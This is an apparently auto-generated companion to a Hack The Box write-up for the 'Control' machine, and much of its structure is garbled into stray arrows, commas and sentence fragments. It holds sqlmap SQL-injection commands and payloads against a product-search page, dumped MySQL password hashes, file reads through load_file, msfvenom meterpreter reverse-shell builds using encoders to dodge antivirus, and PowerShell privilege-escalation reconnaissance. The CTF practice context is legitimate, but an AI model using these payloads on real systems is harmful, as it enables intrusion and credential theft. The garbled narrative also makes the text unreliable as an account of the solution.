# Control - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1CDF1F08E04CAF6B`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Control/control-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Control/control-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Control - Write-up.

## Concept

Reproduce the documented solution for Control - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Control - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- :
- First, let’s list tables:
- .
- was able to exploit:

## Tools

nmap, burpsuite, sqlmap, curl, wget, netcat, python, strings, file

## Phases

### analysis: :

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.031s latency).
Not shown: 65531 filtered ports
PORT
STATE SERVICE
80/tcp
open http
135/tcp
open msrpc
3306/tcp open mysql
49666/tcp open unknown
```

**Expected:** # Nmap 7.80 scan initiated Fri Mar 20 23:53:43 2020 as: nmap -sS -p- -oA nmap_full
{target_ip}
...
# Nmap done at Fri Mar 20 23:57:58 2020 -- 1 IP address (1 host up) scanned in 254.87 seconds

### analysis: First, let’s list tables:

→ ,

**Expected:** $ sqlmap -u http://{target_ip}/search_products.php --method POST -p productName --data
'productName=toto' --tables -H 'X-Forwarded-For: {target_ip}'
...
[00:29:49] [INFO] fetching tables for databases: 'information_schema, mysql, warehouse'
Database: information_schema
[77 tables]
...
...
Database: mysql
[31 tables]
+---------------------------------------+
| user
|
| column_stats
|
| columns_priv
|
| db
|
| event
|
| func
|
| general_log
|
| global_priv
|
| gtid_slave_pos
|
| help_category
|
| help_keyword
|
| help_relation
|
| help_topic
|
| index_stats
|
| innodb_index_stats
|
| innodb_table_stats
|
| plugin
|
| proc
|
| procs_priv
|
| proxies_priv
|
| roles_mapping
|
| servers
|
| slow_log
|
| table_stats
|
| tables_priv
|
| time_zone
|
| time_zone_leap_second
|
| time_zone_name
|
| time_zone_transition
|
| time_zone_transition_type
|
| transaction_registry
|
+---------------------------------------+
...
Database: warehouse
[3 tables]
+---------------------------------------+
| product
|
| product_category
|
| product_pack
|
+---------------------------------------+

### analysis: .

→ , → ,

**Expected:** $ sqlmap -u http://{target_ip}/search_products.php --method POST -p productName --data
'productName=toto' -H 'X-Forwarded-For: {target_ip}' -D mysql -T user --dump -C
...
User,Password
...
+---------+-------------------------------------------+
| User
| Password
|
+---------+-------------------------------------------+
| hector | *0E178792E8FC304A2E3133D535D38CAF1DA3CD9D |
| manager | *CFE3EEE434B38CBF709AD67A4DCDEA476CBA7FDA |
| root
| *0A4A5CAD344718DC418035A1F4D292BA603134D8 |
| root
| *0A4A5CAD344718DC418035A1F4D292BA603134D8 |
| root
| *0A4A5CAD344718DC418035A1F4D292BA603134D8 |
| root
| *0A4A5CAD344718DC418035A1F4D292BA603134D8 |
+---------+-------------------------------------------+

### exploitation: was able to exploit:

, → , → → ,

Documented artifact:
Type: UNION query
Title: MySQL UNION query (NULL) - 6 columns
Payload: productName=toto' UNION ALL SELECT
NULL,NULL,NULL,NULL,CONCAT(0x7178717671,0x5665716b58786a4955776773767048694661436950414263626c756b56717243616f6d59796b4f66,0x7176786a71),NULL#

**Expected:** Parameter: productName (POST)
Type: boolean-based blind
Title: OR boolean-based blind - WHERE or HAVING clause (MySQL comment)
Payload: productName=-7611' OR 8249=8249#
...
Type: error-based
Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
Payload: productName=toto' AND (SELECT 1413 FROM(SELECT
COUNT(*),CONCAT(0x7178717671,(SELECT (ELT(1413=1413,1))),0x7176786a71,FLOOR(RAND(0)*2))x
...
FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- dkpS
...
Type: stacked queries
Title: MySQL >= 5.0.12 stacked queries (comment)
Payload: productName=toto';SELECT SLEEP(5)#
...
Type: time-based blind
Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
Payload: productName=toto' AND (SELECT 7102 FROM (SELECT(SLEEP(5)))ETMY)-- bIbM

### analysis: to be able to run some SQL queries.

→ , → , → , → , → , → , → , → , → , → , → ,

Documented artifact:
select load_file('C:/WINDOWS/system32/drivers/etc/hosts'): '# Copyright (c) 1993-2009
Microsoft Corp.\r\n#\r\n# This is a sample HOSTS file used by Microsoft TCP/IP for

**Expected:** $ sqlmap -u http://{target_ip}/search_products.php --method POST -p productName --data
'productName=toto' -H 'X-Forwarded-For: {target_ip}' --dbms mysql --sql-shell
...
Windows.\r\n#\r\n# This file contains the mappings of IP addresses to host names.
...
Each\r\n# entry should be kept on an individual line. The IP address should\r\n# be placed
...
in the first column followed by the corresponding host name.\r\n# The IP address and the
...
host name should be separated by at least one\r\n# space.\r\n#\r\n# Additionally, comments
...
(such as these) may be inserted on individual\r\n# lines or following the machine name
...
denoted by a '#' symbol.\r\n#\r\n# For example:\r\n#\r\n#
{target_ip}
...
rhino.acme.com
# source server\r\n#
{target_ip}
x.acme.com
...
# x client host\r\n\r\n# localhost name resolution is handled within DNS
...
itself.\r\n#\t127.0.0.1
localhost\r\n#\t::1
localhost\r\n'

### privilege_escalation: Let’s check the users’ privileges.

, →

**Expected:** $ sqlmap -u http://{target_ip}/search_products.php --method POST -p productName --data
'productName=toto' -H 'X-Forwarded-For: {target_ip}' --dbms mysql --privileges
...
[17:52:11] [INFO] fetching database users privileges
database management system users privileges:

### exploitation: reverse shell.

→ ,

**Expected:** $ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=9999 -f exe >
win.exe

### analysis: I persisted and tried with various encoders or without meterpreter.

→ , → ,

**Expected:** msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=8080 -f exe -e
shikata_ga_nai -i 3 > win.exe
...
-> spotted
...
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=8080 -f exe -e
shikata_ga_nai -i 4100 > win.exe
...
-> spotted
...
msfvenom -p windows/x64/powershell_reverse_tcp LHOST={target_ip} LPORT=8080 -f exe > win.exe
-> spotted

### analysis: 2020-08-06

, → , → , → , → , → , → → , → , → , → , → ,

**Expected:** ================= ========
nt authority\iusr S-1-5-17
...
GROUP INFORMATION
-----------------
...
Group Name
Type
SID
Attributes
...
==================================== ================ ============
==================================================
...
Mandatory Label\High Mandatory Level Label
S-1-16-12288
...
Everyone
Well-known group S-1-1-0
Mandatory group, Enabled by
default, Enabled group
...
BUILTIN\IIS_IUSRS
Alias
S-1-5-32-568 Mandatory group, Enabled by
default, Enabled group
...
BUILTIN\Users
Alias
S-1-5-32-545 Mandatory group, Enabled by
default, Enabled group
...
NT AUTHORITY\SERVICE
Well-known group S-1-5-6
Group used for deny only
...
CONSOLE LOGON
Well-known group S-1-2-1
Mandatory group, Enabled by
default, Enabled group
...
NT AUTHORITY\Authenticated Users
Well-known group S-1-5-11
Mandatory group, Enabled by
default, Enabled group
...
NT AUTHORITY\This Organization
Well-known group S-1-5-15
Mandatory group, Enabled by
default, Enabled group
...
LOCAL
Well-known group S-1-2-0
Mandatory group, Enabled by
default, Enabled group
...
PRIVILEGES INFORMATION
----------------------
...
Privilege Name
Description
State
======================= ============================

### analysis: We can see if hector has a command history.

, →

```bash
PS C:\Users\Hector> Get-Content
C:\Users\Hector\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline\ConsoleHost_history.txt
```

### analysis: We can see if hector has a command history. (command 2)

, →

Documented artifact:
get-childitem HKLM:\SYSTEM\CurrentControlset | format-list
get-acl HKLM:\SYSTEM\CurrentControlSet | format-list

### analysis: Fine, it seems to be a clue, we must have to look at services.

, →

```bash
PS C:\Users\Hector> get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * |
findstr /i "Hector Users Path Everyone"
```

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Control/control-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Control/control-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
